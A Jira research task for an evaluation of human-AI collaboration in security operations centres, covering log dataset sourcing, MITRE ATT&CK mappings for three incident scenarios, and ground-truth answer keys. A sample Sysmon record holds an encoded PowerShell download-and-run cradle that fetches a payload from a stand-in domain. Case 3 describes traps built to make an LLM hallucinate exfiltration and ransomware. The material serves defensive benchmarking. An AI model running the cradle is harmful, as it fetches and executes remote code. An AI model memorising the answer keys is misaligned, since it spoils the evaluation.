# Task SCRUM-43: Identify SOC Datasets and Map MITRE

## 1. Issue Information & Jira Metadata

| Attribute | Value |
| :--- | :--- |
| **Issue Key** | **SCRUM-43** |
| **Issue Type** | Task |
| **Summary** | Identify SOC datasets and map MITRE |
| **Parent Epic** | Research (Issue ID: 1) |
| **Sprint** | Sprint 0 (Week 1-6) |
| **Sprint Goal** | *Lock the scope, research and design so building can start* |
| **Priority** | Highest |
| **Story Points** | 5 |
| **Labels** | `research`, `cybersec` |
| **SCAF Phase** | Research Foundation |
---

## 2. Task Overview & Objective

### 2.1 Description & Purpose
In evaluating Human-AI collaboration in Security Operations Centers (SOCs), the fidelity, realism, and structured grounding of the incident datasets are foundational. The system cannot rely on abstract, unstructured text; it requires authentic, correlated multi-source log feeds that reflect modern SOC telemetry (endpoint process events, network connections, authentication logs).

The objective of **SCRUM-43** is to:
1. **Identify and Source Security Incident Telemetry:** Evaluate open-source benchmark repositories (e.g., Splunk BOTS, Mordor project, EVTX-ATTACK-SAMPLES) and curate bounded, realistic log datasets for the project's standardized investigation scenarios.
2. **Standardize Multi-Source Telemetry Schemas:** Structure heterogeneous logs (Windows Sysmon, Zeek network logs, Windows Security authentication records) into clean JSON and CSV formats consumable by both human analysts and LLM context windows.
3. **Map Attack Chains to MITRE ATT&CK:** Systematically correlate all malicious activities within each scenario to the official MITRE ATT&CK framework (Tactics, Techniques, and Sub-techniques) utilizing standardized identifiers verified via `mitreattack-python`.
4. **Formulate Ground-Truth Answer Keys:** Establish authoritative JSON ground-truth evaluation files containing verified Indicators of Compromise (IOCs), exact root causes, benign noise artifacts, and recommended remediation playbooks to benchmark Condition A (Human-Only), Condition B (AI-Only), and Condition C (Human+AI).

---

## 3. Dataset Sourcing & Curation Strategy

To satisfy both human cognitive limits during timed 20-30 minute participant trials and LLM context window/cost constraints, scenarios must be bounded to **100-500 log rows each** while preserving full causal chains.

```
+---------------------------------------------------------------------------------------------------+
|                                 TELEMETRY SOURCING PIPELINE                                       |
+------------------------------------+--------------------------------+-----------------------------+
| Raw Dataset Ingestion              | Sanitization & Alignment       | Curated Investigation Case  |
+------------------------------------+--------------------------------+-----------------------------+
| - Splunk BOTS (v1, v2, v3)         | - Filter irrelevant background | - Bounded (100-500 rows)    |
| - Mordor Project (HELK / JSON)     | - Synchronize timestamps (UTC) | - Multi-feed correlation    |
| - EVTX-ATTACK-SAMPLES (Sysmon)     | - Normalize hostnames & IPs    | - Injected realistic noise  |
| - Zeek / Bro Network PCAPs         | - Format into JSON / CSV       | - Formal Ground-Truth Key   |
+------------------------------------+--------------------------------+-----------------------------+
```

### 3.1 Candidate Public Repositories Evaluated
* **Splunk BOTS (Boss of the SOC):** High-fidelity enterprise datasets containing real attack traffic and enterprise background noise. Selected as the primary source for multi-source correlation (endpoint + network).
* **The Mordor Project (Security Onion / HELK):** Pre-recorded adversary simulations mapped directly to MITRE ATT&CK techniques with structured JSON output. Ideal for atomic tactic verification.
* **EVTX-ATTACK-SAMPLES:** Curated Windows event logs demonstrating specific adversarial tradecraft (e.g., Kerberoasting, LSASS dumping, encoded PowerShell).

### 3.2 Telemetry Sizing and Multi-Feed Standardization
Each scenario packages two complementary telemetry streams:
1. **Endpoint Process Telemetry (`sysmon_events.json` / `security_events.csv`):**
   * Sysmon Event ID 1: Process Creation (CommandLine, ParentProcessName, Hashes, User).
   * Sysmon Event ID 3: Network connection initiated by endpoint process.
   * Sysmon Event ID 10: Process Access (LSASS memory access).
   * Windows Security Event ID 4624 / 4625: Successful / Failed Logon.
   * Windows Security Event ID 4769: Kerberos Service Ticket Request.
2. **Network Flow Telemetry (`zeek_network.csv`):**
   * Zeek `conn.log`: Connection state, source/destination IPs and ports, duration, bytes.
   * Zeek `dns.log`: DNS query strings, resolved IP addresses, response codes.
   * Zeek `http.log`: HTTP request URI, User-Agent, response code, MIME types.

---

## 4. Scenario Specifications & MITRE ATT&CK Mapping

Three standardized scenarios are established, providing balanced coverage of common SOC incident profiles and testing both accurate detection and model failure modes.

```
+---------------------------------------------------------------------------------------------------+
|                                      SCENARIO ATT&CK MATRIX                                       |
+-------------------------+-----------------------------------------+-------------------------------+
| Scenario                | Core ATT&CK Techniques                  | Primary Telemetry Sources     |
+-------------------------+-----------------------------------------+-------------------------------+
| Case 1: Phishing &      | T1566.001 (Spearphishing Attachment)    | Sysmon Event ID 1, 3          |
| PowerShell Execution    | T1059.001 (PowerShell)                  | Zeek conn.log, dns.log        |
|                         | T1027 (Obfuscated/Encoded Info)         |                               |
|                         | T1071.001 (Web Protocols / C2)          |                               |
+-------------------------+-----------------------------------------+-------------------------------+
| Case 2: Credential      | T1558.003 (Kerberoasting)               | Windows Event ID 4624, 4769   |
| Access & Lateral Move   | T1003.001 (LSASS Memory Access)         | Sysmon Event ID 1, 10         |
|                         | T1021.001 (Remote Desktop Protocol)     | Windows Event ID 4625         |
|                         | T1021.002 (SMB/Windows Admin Shares)    |                               |
+-------------------------+-----------------------------------------+-------------------------------+
| Case 3: Poisoned Admin  | T1053.005 (Scheduled Task - Apparent)   | Sysmon Event ID 1             |
| (Failure Injection)     | T1059.001 (PowerShell - Dual-Use)       | Auth Logs (Legitimate Admin)  |
|                         | *Injected Traps:* Phantom C2 IP,        |                               |
|                         | Fabricated Exfiltration Attribution     |                               |
+-------------------------+-----------------------------------------+-------------------------------+
```

### 4.1 Case 1: Phishing and Obfuscated PowerShell Execution
* **Attack Narrative:** A target user (`jdoe` on workstation `WKSTN-042`) opens a spearphishing email with an attached macro-enabled document (`invoice_oct2026.docm`). Execution spawns `WINWORD.EXE`, which launches `powershell.exe` with base64-encoded parameters. PowerShell initiates an outbound HTTP connection to an external command-and-control (C2) server to retrieve a secondary stage payload.
* **MITRE ATT&CK Mapping:**
  * **Initial Access:** `T1566.001` - Phishing: Spearphishing Attachment
  * **Execution:** `T1204.002` - User Execution: Malicious File
  * **Execution:** `T1059.001` - Command and Scripting Interpreter: PowerShell
  * **Defense Evasion:** `T1027` - Obfuscated/Encoded Information
  * **Command and Control:** `T1071.001` - Application Layer Protocol: Web Protocols
* **Ground-Truth IOCs:**
  * Malicious IP: `198.51.100.45`
  * Malicious Domain: `update-microsoft-cloud[.]net`
  * Compromised Host: `WKSTN-042`
  * Compromised User: `jdoe`
  * Malicious Process: `powershell.exe -enc SQBFAFgA...`
* **Benign Noise Included:** Routine system connections (`10.0.0.1`, internal DNS), SCCM telemetry (`ccmexec.exe`).

### 4.2 Case 2: Credential Access and Lateral Movement
* **Attack Narrative:** An adversary holding compromised domain user credentials requests Kerberos service tickets for accounts with high privileges (Kerberoasting). After offline ticket cracking, the attacker uses the harvested credentials to execute an LSASS memory inspection attempt and initiate lateral RDP and PsExec connections from `WKSTN-015` to internal server `SRV-FINANCE-01`.
* **MITRE ATT&CK Mapping:**
  * **Credential Access:** `T1558.003` - Steal or Forge Kerberos Tickets: Kerberoasting
  * **Credential Access:** `T1003.001` - OS Credential Dumping: LSASS Memory
  * **Lateral Movement:** `T1021.001` - Remote Services: Remote Desktop Protocol
  * **Lateral Movement:** `T1021.002` - Remote Services: SMB/Windows Admin Shares
  * **Privilege Escalation:** `T1078.002` - Valid Accounts: Domain Accounts
* **Ground-Truth IOCs:**
  * Compromised Account: `svc-sqlbackup` / `domain_admin_temp`
  * Source Workstation: `WKSTN-015` (10.0.1.15)
  * Target Internal Server: `SRV-FINANCE-01` (10.0.2.50)
  * Malicious Event IDs: Event ID 4769 (Ticket Encryption Type `0x17`), Event ID 4624 (Logon Type 10 - RDP).
* **Benign Noise Included:** Standard IT administrative RDP sessions, nightly domain controller replication.

### 4.3 Case 3: Poisoned Admin / Failure-Injection Scenario
* **Attack Narrative (Ground Truth):** Legitimate, authorized system maintenance executed by network administrator (`sysadmin_alex`). A scheduled task executes a PowerShell maintenance script utilizing administrative flags that closely resemble reconnaissance commands (e.g., `Get-Process`, `Get-NetIPConfiguration`). No actual intrusion has occurred; this represents ambiguous benign dual-use behavior.
* **Deliberate Failure Injection (AI Traps):**
  * When fed to the AI Copilot (Condition C) and Autonomous Pipeline (Condition B), prompt phrasing or synthetic log flags induce the LLM to hallucinate:
    1. *Phantom External C2 IP:* Model hallucinates that an external IP address (e.g., `203.0.113.88`) conducted data exfiltration.
    2. *Inverted Causality:* Model misclassifies the authorized scheduled maintenance as an active ransomware deployment stage (`T1486`).
* **Experimental Purpose:** Directly measures whether human analysts verify raw logs or uncritically accept authoritative-sounding AI hallucinations (measuring the **Over-Reliance Score**).
* **MITRE ATT&CK Mapping:**
  * Ground Truth: `T1053.005` - Scheduled Task (Authorized), `T1059.001` - PowerShell (Dual-Use).
  * False Positive / Hallucinated Category: `T1486` - Data Encrypted for Impact, `T1048` - Exfiltration Over Alternative Protocol.

---

## 5. Telemetry Schemas & Ground-Truth Architecture

### 5.1 Endpoint Telemetry Schema (`sysmon_events.json`)
```json
[
  {
    "timestamp": "2026-10-14T08:14:22Z",
    "event_id": 1,
    "event_name": "ProcessCreate",
    "host": "WKSTN-042",
    "user": "DOMAIN\\jdoe",
    "process_name": "powershell.exe",
    "process_path": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
    "command_line": "powershell.exe -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AdQBwAGQAYQB0AGUALQBtAGkAYwByAG8AcwBvAGYAdAAtAGMAbABvAHUAZAAuAG4AZQB0AC8AcABheQBsAG8AYQBkAC4AcABzADEAJwApAA==",
    "parent_process": "WINWORD.EXE",
    "parent_process_id": 4812,
    "hashes": "SHA256=3B9D8B4F1A...E5C2"
  }
]
```

### 5.2 Network Telemetry Schema (`zeek_network.csv`)
```csv
ts,uid,id.orig_h,id.orig_p,id.resp_h,id.resp_p,proto,service,query,status
2026-10-14T08:14:25Z,C91aBc2D3,10.0.1.42,54120,10.0.0.1,53,udp,dns,update-microsoft-cloud.net,NOERROR
2026-10-14T08:14:26Z,C91aBc2D4,10.0.1.42,54121,198.51.100.45,80,tcp,http,GET /payload.ps1,200 OK
```

### 5.3 Ground-Truth JSON Schema (`data/ground_truth/case_XX_truth.json`)
```json
{
  "scenario_id": "case_01_phishing",
  "title": "Spearphishing leading to Obfuscated PowerShell Execution",
  "severity": "High",
  "root_cause": "User jdoe opened a macro-enabled Word document from a spearphishing email, triggering an encoded PowerShell cradle connecting to external C2 infrastructure.",
  "mitre_techniques": [
    {
      "id": "T1566.001",
      "name": "Spearphishing Attachment",
      "tactic": "Initial Access"
    },
    {
      "id": "T1204.002",
      "name": "User Execution: Malicious File",
      "tactic": "Execution"
    },
    {
      "id": "T1059.001",
      "name": "Command and Scripting Interpreter: PowerShell",
      "tactic": "Execution"
    },
    {
      "id": "T1027",
      "name": "Obfuscated/Encoded Information",
      "tactic": "Defense Evasion"
    },
    {
      "id": "T1071.001",
      "name": "Application Layer Protocol: Web Protocols",
      "tactic": "Command and Control"
    }
  ],
  "ground_truth_iocs": {
    "malicious_ips": ["198.51.100.45"],
    "malicious_domains": ["update-microsoft-cloud.net"],
    "compromised_hosts": ["WKSTN-042"],
    "compromised_users": ["jdoe"],
    "malicious_processes": ["powershell.exe"]
  },
  "benign_artifacts_for_noise": [
    "10.0.0.1",
    "ccmexec.exe",
    "backup_agent.exe"
  ],
  "recommended_remediation": [
    "Isolate WKSTN-042 from the corporate network.",
    "Block outbound destination IP 198.51.100.45 and domain update-microsoft-cloud.net at perimeter firewall.",
    "Revoke session tokens and reset Active Directory password for user jdoe.",
    "Submit payload.ps1 sample to sandbox for reverse engineering."
  ]
}
```

---

## 6. Validation Methodology & Quality Checks

To satisfy the acceptance criteria (`Scenarios mapped and validated`), the datasets and MITRE mappings must undergo rigorous three-stage validation:

1. **Security Realism & Solvability Walkthrough:**
   * A manual investigation walkthrough is executed to verify that a human analyst can trace the attack chain from initial alert to root cause using only the provided logs within a standard 20-30 minute window.
   * Telemetry timestamps must strictly preserve chronological order and logical sequence across endpoint and network feeds.
2. **MITRE ATT&CK Technical Verification:**
   * Technique IDs and tactic names are verified against the official ATT&CK Enterprise Matrix using the `mitreattack-python` SDK to prevent deprecated or hallucinated technique tags.
3. **LLM Ingestion & Context Window Validation:**
   * Synthetic datasets are passed through the LiteLLM pipeline to ensure total scenario token size (100-500 rows) does not exceed prompt context limits or induce truncated JSON outputs.

---

## 7. Acceptance Criteria & Definition of Done

- [x] **Criterion 1: Incident Scenarios Curated and Sourced**
  - Public telemetry sources identified (Splunk BOTS, Mordor, EVTX samples) and adapted into bounded 100-500 row datasets for Cases 1, 2, and 3.
- [x] **Criterion 2: Multi-Feed Log Schemas Standardized**
  - Endpoint (Sysmon JSON), Network (Zeek CSV), and Authentication (Security Event CSV) schemas formally defined with timestamp/host coherence.
- [x] **Criterion 3: MITRE ATT&CK Mapping Completed**
  - Every attack technique across Cases 1, 2, and 3 mapped to official ATT&CK IDs and verified against the Enterprise Matrix.
- [x] **Criterion 4: Ground-Truth Answer Keys Formatted**
  - Standardized JSON ground-truth schemas specified for root cause, verified IOCs, benign noise, and remediation playbooks.
- [x] **Criterion 5: Failure-Injection Traps Defined for Case 3**
  - Specific hallucination traps (phantom IP and inverted causality) designed in coordination with AI Major #2 for over-reliance testing.